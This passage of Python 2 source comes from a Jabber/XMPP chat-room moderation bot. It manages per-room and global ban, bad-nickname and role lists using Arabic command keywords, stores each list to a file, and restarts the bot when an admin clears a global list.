          BANST[s[1]][xp][wp]={}
          BANST[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(STATUSBAD, str(BANST))
          reply(t, s, s[2]+' : '+Xacl[28])

        else: reply(t, s, s[2]+' : '+XMSG1)   
       else: reply(t, s, s[2]+' : '+XMSG2)
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29])
    except: reply(t, s, s[2]+' : '+XMSG5)
    return						
   if sp[0] == Xacl[13]:
    try:
     if ":" in p:
      if " *" in p:
       xp = p.split(": ")[1].split(" *")[0]                                
       if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0]
         try:
          tpx1=p.split("# ",1)[1]
         except: tpx1=s[2]                                                               
         if not xp in smart[s[1]].keys():                                                                     
          smart[s[1]][xp]={}
          smart[s[1]][xp][wp]={}
          smart[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(smart_FILE, str(smart))
          reply(t, s, s[2]+' : '+Xacl[27])
         else:
          del smart[s[1]][xp]
          write_file(smart_FILE, str(smart))                                                              
          smart[s[1]][xp]={}
          smart[s[1]][xp][wp]={}
          smart[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(smart_FILE, str(smart))
          reply(t, s, s[2]+' : '+Xacl[28])
        else: reply(t, s, s[2]+' : '+Xacl[34])
       elif "قول".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0]
         tpx1=p.split("# ",1)[1]                                                                  
         if not xp in msgx[s[1]].keys():                                                                     
          msgx[s[1]][xp]={}
          msgx[s[1]][xp][wp]={}
          msgx[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(msgx_FILE, str(msgx))
          reply(t, s, s[2]+' : '+Xacl[27])
         else:
          del msgx[s[1]][xp]
          write_file(msgx_FILE, str(msgx))
          msgx[s[1]][xp]={}
          msgx[s[1]][xp][wp]={}
          msgx[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(msgx_FILE, str(msgx))
          reply(t, s, s[2]+' : '+Xacl[28])                                                                        
        else: reply(t, s, s[2]+' : '+Xacl[34])                                                             
       else: reply(t, s, s[2]+' : '+Xacl[33])
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29]) 
    except: reply(t, s, s[2]+' : '+XMSG5)
    return
   if sp[0] == Xacl[14]:
    try:
     if ":" in p:
      if " *" in p:
       xp = sp[2]                               
       if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
        if "#" in p:
         wp=p.split("* ")[1].split(" #")[0]
         try:
          tpx1=p.split("# ",1)[1]
         except: tpx1=s[2]                                                                  
         if not xp in BADNICK[s[1]].keys():                                                                     
          BADNICK[s[1]][xp]={}
          BADNICK[s[1]][xp][wp]={}
          BADNICK[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BADNICK_FILE, str(BADNICK))
          reply(t, s, s[2]+' : '+Xacl[27])
         else: 
          del BADNICK[s[1]][xp]
          write_file(BADNICK_FILE, str(BADNICK))		  
          BADNICK[s[1]][xp]={}
          BADNICK[s[1]][xp][wp]={}
          BADNICK[s[1]][xp][wp][tpx1]={}                                                                                 
          write_file(BADNICK_FILE, str(BADNICK))
          reply(t, s, s[2]+' : '+Xacl[28])

        else: reply(t, s, s[2]+' : '+XMSG1)   
       else: reply(t, s, s[2]+' : '+XMSG2)
      else: reply(t, s, s[2]+' : '+Xacl[30])    
     else: reply(t, s, s[2]+' : '+Xacl[29])
    except: reply(t, s, s[2]+' : '+XMSG5)
    return	
   try:                                       
    if Xacl[1] == sp[0] and " " not in p:
     del BANOS[s[1]]
     write_file(BANOS_FILE, str(BANOS))
     del BANOS_2[s[1]]
     write_file(BANOS_2_FILE, str(BANOS_2))	 
     del BADall[s[1]]
     write_file(BADall_FILE, str(BADall))     
     del BANCAPS[s[1]]
     write_file(BANCAPS_FILE, str(BANCAPS))
     del BANRES[s[1]]
     write_file(BANRES_FILE, str(BANRES))
     del BANDO[s[1]]
     write_file(BANDO_FILE, str(BANDO))
     del BANJID[s[1]]
     write_file(BANJID_FILEX, str(BANJID))
     del BANST[s[1]]
     write_file(STATUSBAD, str(BANST))
     del smart[s[1]]
     write_file(smart_FILE, str(smart))
     del msgx[s[1]]
     write_file(msgx_FILE, str(msgx))
     del BADNICK[s[1]]
     write_file(BADNICK_FILE, str(BADNICK))
     del ROLEX[s[1]]
     write_file(ROLEX_FILE, str(ROLEX))                                
     reply(t, s, s[2]+' : '+Xacl[43])
     return
    elif Xacl[1] == sp[0] and Xacl[15] in p:    
     del ROLEX[s[1]]
     write_file(ROLEX_FILE, str(ROLEX))
     reply(t, s, s[2]+' : '+Xacl[44])
     return                         
    elif Xacl[1] == sp[0] and Xacl[8] in p and Xacl[10] not in p:    
     del BANOS[s[1]]
     write_file(BANOS_FILE, str(BANOS))
     reply(t, s, s[2]+' : '+Xacl[45])
     return   
    elif Xacl[1] == sp[0] and Xacl_1[0] in p and Xacl[10] not in p:    
     del BANOS_2[s[1]]
     write_file(BANOS_2_FILE, str(BANOS_2))
     reply(t, s, s[2]+' : '+Xacl[45])
     return  	 
    elif Xacl[1] == sp[0] and Xacl[9] in p:
     del BANCAPS[s[1]]
     write_file(BANCAPS_FILE, str(BANCAPS))
     reply(t, s, s[2]+' : '+Xacl[46])
     return
    elif Xacl[1] == sp[0] and Xacl[7] in p:    
     del BANRES[s[1]]
     write_file(BANRES_FILE, str(BANRES))
     reply(t, s, s[2]+' : '+Xacl[47])
     return
    elif Xacl[1] == sp[0] and Xacl[10] in p:     
     del BANDO[s[1]]
     write_file(BANDO_FILE, str(BANDO))
     reply(t, s, s[2]+' : '+Xacl[48])
     return
    elif Xacl[1] == sp[0] and Xacl[11] in p:     
     del BANJID[s[1]]
     write_file(BANJID_FILEX, str(BANJID))
     reply(t, s, s[2]+' : '+Xacl[49])
     return
    elif Xacl[1] == sp[0] and Xacl[12] in p:     
     del BANST[s[1]]
     write_file(STATUSBAD, str(BANST))
     reply(t, s, s[2]+' : '+Xacl[50])
     return
    elif Xacl[1] == sp[0] and Xacl[16] in p:     
     del BADall[s[1]]
     write_file(BADall_FILE, str(BADall))
     reply(t, s, s[2]+' : '+Xacl[51])
     return
    elif Xacl[1] == sp[0] and Xacl[13] in p:
     del smart[s[1]]
     write_file(smart_FILE, str(smart))
     del msgx[s[1]]
     write_file(msgx_FILE, str(msgx))                        
     reply(t, s, s[2]+' : '+Xacl[52])
     return
    elif Xacl[1] == sp[0] and Xacl[14] in p:
     del BADNICK[s[1]]
     write_file(BADNICK_FILE, str(BADNICK))
     reply(t, s, s[2]+' : '+Xacl[53])
     return
    elif Xacl[1] == sp[0] and Xacl[14] not in sp[1] and Xacl[13] not in sp[1] and Xacl[16] not in sp[1] and Xacl[12] not in sp[1] and Xacl[11] not in sp[1] and Xacl[10] not in sp[1] and Xacl[7] not in sp[1] and Xacl[9] not in sp[1] and Xacl[8] not in sp[1]:
     reply(t, s, s[2]+' : '+Xacl[54])
     return	 
   except: reply(t, s, s[2]+' : '+Xacl[54])
   try:                                       
    if p in Xacl[2] and " " not in p:   
     if Wacc == "100":  	
      write_file(GBANOS_FILE, str('{}'))
      write_file(GBANCAPS_FILE, str('{}'))
      write_file(GBANRES_FILE, str('{}'))
      write_file(GBANDO_FILE, str('{}'))
      write_file(GBANJID_FILEX, str('{}'))
      write_file(GSTATUSBAD, str('{}'))
      write_file(Gsmart_FILE, str('{}'))
      write_file(Gmsgx_FILE, str('{}'))
      write_file(GBADNICK_FILE, str('{}'))
      write_file(GBADall_FILE, str('{}'))        
      reply(t, s, s[2]+' : '+Xacl[55])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return   
     else: reply(t, s, s[2]+' : '+XMSG12)	                      
    elif sp[0] == Xacl[2] and sp[1] == Xacl[17]:   
     if Wacc == "100":  	
      write_file(GBANOS_FILE, str('{}'))
      reply(t, s, s[2]+' : '+Xacl[56])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	 	  
    elif sp[0] == Xacl[2] and sp[1] == Xacl[20]:
     if Wacc == "100":  	
      write_file(GBANCAPS_FILE, str('{}'))
      reply(t, s, s[2]+' : '+Xacl[57])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	 	  
    elif sp[0] == Xacl[2] and sp[1] == Xacl[18]:  
     if Wacc == "100":  	
      write_file(GBANRES_FILE, str('{}'))
      reply(t, s, s[2]+' : '+Xacl[58])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	 	  
    elif sp[0] == Xacl[2] and sp[1] == Xacl[19]:     
     if Wacc == "100":  	
      write_file(GBANDO_FILE, str('{}'))
      reply(t, s, s[2]+' : '+Xacl[59])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	 	  
    elif sp[0] == Xacl[2] and sp[1] == Xacl[21]:
     if Wacc == "100":  	
      write_file(GBANJID_FILEX, str('{}'))
      reply(t, s, s[2]+' : '+Xacl[60])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	 	  
    elif sp[0] == Xacl[2] and sp[1] == Xacl[22]:
     if Wacc == "100":  	
      write_file(GSTATUSBAD, str('{}'))
      reply(t, s, s[2]+' : '+Xacl[61])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	 	  
    elif sp[0] == Xacl[2] and sp[1] == Xacl[24]:
     if Wacc == "100":  	
      write_file(Gsmart_FILE, str('{}'))
      write_file(Gmsgx_FILE, str('{}'))                      
      reply(t, s, s[2]+' : '+Xacl[63])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)	 	 
    elif sp[0] == Xacl[2] and sp[1] == Xacl[23]:
     if Wacc == "100":  	
      write_file(GBADNICK_FILE, str('{}')) 	
      reply(t, s, s[2]+' : '+Xacl[64])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)
    elif sp[0] == Xacl[2] and sp[1] == Xacl[25]:
     if Wacc == "100":  	
      write_file(GBADall_FILE, str('{}')) 	
      reply(t, s, s[2]+' : '+Xacl[62])
      time.sleep(5)
      p = domish.Element(('jabber:client', 'presence'))
      p['type'] = 'unavailable'
      p.addElement('status').addContent(u'BoT AuTo ResTarT')
      for x in CLIENTS.keys():
       reactor.callFromThread(dd, p, CLIENTS[x])
      reactor.stop()
      time.sleep(2)
      os.execl(sys.executable, sys.executable, sys.argv[0])      
      return
     else: reply(t, s, s[2]+' : '+XMSG12)   
    elif sp[0] == Xacl[2] and sp[1] != Xacl[25]:
     reply(t, s, s[2]+' : '+Xacl[65])  	 
   except: reply(t, s, s[2]+' : '+Xacl[65])

   try:
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[15]:                
                                try:
                                        if ":" in p:
                                                if "member" in p.split(":",1)[1].split("-")[0] or "moderator" in p.split(":",1)[1].split("-")[0] or "none" in p.split(":",1)[1].split("-")[0] or "visitor" in p.split(":",1)[1].split("-")[0]:                  
                                                        if " *" in p:
                                                                xp = p.split(": ")[1].split(" *")[0]
                                                                if "فصل".decode('utf8') in p.split("*",1)[1] or "طرد".decode('utf8') in p.split("*",1)[1]:
                                                                        if "#" in p:                                                              
                                                                                if xp in ROLEX[s[1]].keys():
                                                                                        del ROLEX[s[1]][xp]                                                                               
                                                                                        write_file(ROLEX_FILE, str(ROLEX))
                                                                                        reply(t, s, s[2]+' : '+XMSG9)
                                                                                else: reply(t, s, s[2]+' : '+XMSG10)                                                                              
                                                                        else: reply(t, s, s[2]+' : '+Xacl[74]%(sp[0]+" "+sp[1]+" "+sp[2]+" "+sp[3]+" "+sp[4]+" "+sp[5]))  
                                                                elif "none" in p.split("*",1)[1].split("$")[0] or "visitor" in p.split("*",1)[1].split("$")[0] or "member" in p.split("*",1)[1].split("$")[0]:
                                                                        if "|" in p:
                                                                                if xp in ROLEX[s[1]].keys():
                                                                                        del ROLEX[s[1]][xp]                                                                              
                                                                                        write_file(ROLEX_FILE, str(ROLEX))
                                                                                        reply(t, s, s[2]+' : '+XMSG9)
                                                                                else: reply(t, s, s[2]+' : '+XMSG10)
                                                                        else: reply(t, s, s[2]+' : '+Xacl[75]%(sp[0]+" "+sp[1]+" "+sp[2]+" "+sp[3]+" "+sp[4]+" "+sp[5]))                                                                 
                                                                else: reply(t, s, s[2]+' : '+Xacl[73]%(sp[3],sp[3],sp[3],sp[3],sp[3])) 
                                                        else: reply(t, s, s[2]+' : '+Xacl[72])  
                                                else: reply(t, s, s[2]+' : '+Xacl[71])                                              
                                                                              
                                        else: reply(t, s, s[2]+' : '+Xacl[70])                                                 
                                except: reply(t, s, s[2]+' : '+"error")                  
                                return                               
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[8]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0] 
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]		 
          if xp in BANOS[s[1]].keys():
           del BANOS[s[1]][xp]                                                                               
           write_file(BANOS_FILE, str(BANOS))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+Xacl[34])   
        else: reply(t, s, s[2]+' : '+Xacl[31])
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29]) 
                                        
     except: reply(t, s, s[2]+' : '+XMSG5)
     return	  
	 
    if sp[0] ==Xacl[5] and sp[1] ==Xacl_1[0]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:
          wp=p.split("* ")[1].split(" #")[0] 
          try:
           tpx1=p.split("# ",1)[1]
          except: tpx1=s[2]		 
          if xp in BANOS_2[s[1]].keys():
           del BANOS_2[s[1]][xp]                                                                               
           write_file(BANOS_2_FILE, str(BANOS_2))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+Xacl[34])   
        else: reply(t, s, s[2]+' : '+Xacl[31])
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29]) 
                                        
     except: reply(t, s, s[2]+' : '+XMSG5)
     return	 	 
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[9]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if bndx[0] in p.split("* ",1)[1] or bndx[1] in p.split("* ",1)[1]:
         if "#" in p:	 
          if xp in BANCAPS[s[1]].keys():
           del BANCAPS[s[1]][xp]                                                                               
           write_file(BANCAPS_FILE, str(BANCAPS))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+Xacl[34])   
        else: reply(t, s, s[2]+' : '+Xacl[32])
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                            
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[7]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:	 
          if xp in BANRES[s[1]].keys():
           del BANRES[s[1]][xp]                                                                               
           write_file(BANRES_FILE, str(BANRES))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                               
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[10]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:	 
          if xp in BANDO[s[1]].keys():
           del BANDO[s[1]][xp]                                                                               
           write_file(BANDO_FILE, str(BANDO))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                               
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[11]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p: 
          if xp in BANJID[s[1]].keys():
           del BANJID[s[1]][xp]                                                                               
           write_file(BANJID_FILEX, str(BANJID))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                               
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[16]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p: 
          if xp in BADall[s[1]].keys():
           del BADall[s[1]][xp]                                                                               
           write_file(BADall_FILE, str(BADall))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                               
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[12]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p: 
          if xp in BANST[s[1]].keys():
           del BANST[s[1]][xp]                                                                               
           write_file(STATUSBAD, str(BANST))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                               
     except: reply(t, s, s[2]+' : '+XMSG5)
     return
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[13]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                    
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:                                                           
          if xp in smart[s[1]].keys():
           del smart[s[1]][xp]                                                                            
           write_file(smart_FILE, str(smart))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)
         else: reply(t, s, s[2]+' : '+XMSG1)
        elif "قول".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p:                                                          
          if xp in msgx[s[1]].keys():
           del msgx[s[1]][xp]                                                                            
           write_file(msgx_FILE, str(msgx))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)
         else: reply(t, s, s[2]+' : '+XMSG1)                                                                
        else: reply(t, s, s[2]+' : '+Xacl[33])                              
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                               
     except: reply(t, s, s[2]+' : '+XMSG5)
    if sp[0] ==Xacl[5] and sp[1] ==Xacl[14]:                
     try:
      if ":" in p:
       if " *" in p:
        xp = sp[3]                                
        if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
         if "#" in p: 
          if xp in BADNICK[s[1]].keys():
           del BADNICK[s[1]][xp]                                                                               
           write_file(BADNICK_FILE, str(BADNICK))
           reply(t, s, s[2]+' : '+XMSG9)
          else: reply(t, s, s[2]+' : '+XMSG10)		 
         else: reply(t, s, s[2]+' : '+XMSG1)   
        else: reply(t, s, s[2]+' : '+XMSG2)
       else: reply(t, s, s[2]+' : '+Xacl[30])    
      else: reply(t, s, s[2]+' : '+Xacl[29])                               
     except: reply(t, s, s[2]+' : '+XMSG5)
     return   
    if sp[0] ==Xacl[5] and Xacl[8] not in p and Xacl[9] not in p and Xacl[7] not in p and Xacl[10] not in p and Xacl[11] not in p and Xacl[12] not in p and Xacl[13] not in p and Xacl[14] not in p and Xacl[15] not in p and Xacl[16] not in p:  
     reply(t, s, s[2]+' : '+Xacl[68])                        	 
   except: reply(t, s, s[2]+' : '+Xacl[68])                        
   try:
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[17]:  
     if Wacc == "100":  	
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p:
           wp=p.split("* ")[1].split(" #")[0] 
           try:
            tpx1=p.split("# ",1)[1]
           except: tpx1=s[2]		 
           if xp in GBANOS:
            del GBANOS[xp]                                                                               
            write_file(GBANOS_FILE, str(GBANOS))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)		 
          else: reply(t, s, s[2]+' : '+Xacl[34])   
         else: reply(t, s, s[2]+' : '+Xacl[31])
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                                   
      except: reply(t, s, s[2]+' : '+XMSG5)
      return	 
     else: reply(t, s, s[2]+' : '+XMSG12)	
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[20]:   
     if Wacc == "100":  	
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                
         if bndx[0] in p.split("* ",1)[1] or bndx[1] in p.split("* ",1)[1]:
          if "#" in p:	 
           if xp in GBANCAPS:
            del GBANCAPS[xp]                                                                               
            write_file(GBANCAPS_FILE, str(GBANCAPS))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)		 
          else: reply(t, s, s[2]+' : '+Xacl[34])   
         else: reply(t, s, s[2]+' : '+Xacl[32])
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                            
      except: reply(t, s, s[2]+' : '+XMSG5)
      return	 
     else: reply(t, s, s[2]+' : '+XMSG12)	
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[18]:    
     if Wacc == "100": 	
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p:	 
           if xp in GBANRES:
            del GBANRES[xp]                                                                               
            write_file(GBANRES_FILE, str(GBANRES))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)		 
          else: reply(t, s, s[2]+' : '+XMSG1)   
         else: reply(t, s, s[2]+' : '+XMSG2)
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                               
      except: reply(t, s, s[2]+' : '+XMSG5)
      return	
     else: reply(t, s, s[2]+' : '+XMSG12)
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[25]:    
     if Wacc == "100": 	
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p:	 
           if xp in GBADall:
            del GBADall[xp]                                                                               
            write_file(GBADall_FILE, str(GBADall))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)		 
          else: reply(t, s, s[2]+' : '+XMSG1)   
         else: reply(t, s, s[2]+' : '+XMSG2)
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                               
      except: reply(t, s, s[2]+' : '+XMSG5)
      return	
     else: reply(t, s, s[2]+' : '+XMSG12)     
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[19]:  
     if Wacc == "100": 		
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p:	 
           if xp in GBANDO:
            del GBANDO[xp]                                                                               
            write_file(GBANDO_FILE, str(GBANDO))
            reply(t, s, s[2]+' : '+XMSG9)
           else: reply(t, s, s[2]+' : '+XMSG10)		 
          else: reply(t, s, s[2]+' : '+XMSG1)   
         else: reply(t, s, s[2]+' : '+XMSG2)
        else: reply(t, s, s[2]+' : '+Xacl[30])    
       else: reply(t, s, s[2]+' : '+Xacl[29])                               
      except: reply(t, s, s[2]+' : '+XMSG5)
      return	  
     else: reply(t, s, s[2]+' : '+XMSG12)	
    if sp[0] ==Xacl[6] and sp[1] ==Xacl[21]:   
     if Wacc == "100": 	
      try:
       if ":" in p:
        if " *" in p:
         xp = sp[3]                                
         if "فصل".decode('utf8') in p.split("* ",1)[1] or "طرد".decode('utf8') in p.split("* ",1)[1] or "حجب".decode('utf8') in p.split("* ",1)[1]:
          if "#" in p: 
           if xp in GBANJID:
            del GBANJID[xp]                                                                               
